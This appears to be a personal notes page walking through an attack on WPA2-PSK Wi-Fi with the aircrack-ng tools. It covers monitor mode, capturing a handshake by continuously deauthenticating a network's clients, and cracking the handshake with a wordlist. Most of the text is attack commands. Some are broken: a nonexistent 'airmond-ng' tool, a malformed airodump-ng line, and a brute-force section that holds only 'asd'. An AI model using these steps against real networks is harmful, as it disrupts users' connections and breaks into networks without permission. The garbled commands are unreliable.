#web #wifi

# Information

We will use aircrack, airodump, aireplay-ng and airmond-ng to attack WPA, which can be found in the **aircrack** package. 

First, we need to settle down some definitions:

- **SSID**: the name of the network
- **ESSID**: an SSID that apply multiple access points
- **BSSID**: MAC address
- **WPA2-PSK**: you need the password for it
- **WPA2-EAP**: requires a username and a password, which sent to a RADIUS
- **RADIUS**: server that authenticates clients

# Exploit

For captured handshakes, we want to use brute force against WPA2-PSK. This method will not work against EAP, because that requires a username as well, which functions as a salt. The minimum lenght for WPA2-PSK password is **8 characters**. 

## Starting

`ip a` to list the network interfaces, and after we found it, we make sure we killed the network managers via the command `airmond-ng check kill`. Then we will run `airmon-ng start <interface>`. This moves our card into monitor mode. `airodump-ng --BSSID <wifi-mac> <interface> --c 1,6,11 <interface> -w output.cap` 

## Getting the handshake

First, we want to check the BSSID-s of the networks available. For this, we will run simply `airodump-ng`.  Take the channel and the BSSID, then run `airodump-ng -d<wifi-bssid> <interface> -c  <channel> -w output.cap`. While this is running, we want to de-authenticate the devices, so when they connect back automatically, we can get its handshake, we will do this via aireplay-ng by the following command: `aireplay-ng --deauth 0 -a <BSSID> -c <BSSID of the user we got its handshake> <interface>`. After a short period of time, we can exit aireplay-ng and we should be able to see the handshake above the process of the airodump-ng.
## Cracking the handshake

Wordlist Attack:
`aircrack-ng <captured .cap file> -w <wordlist file>`.

Brute Force Attack:
`asd`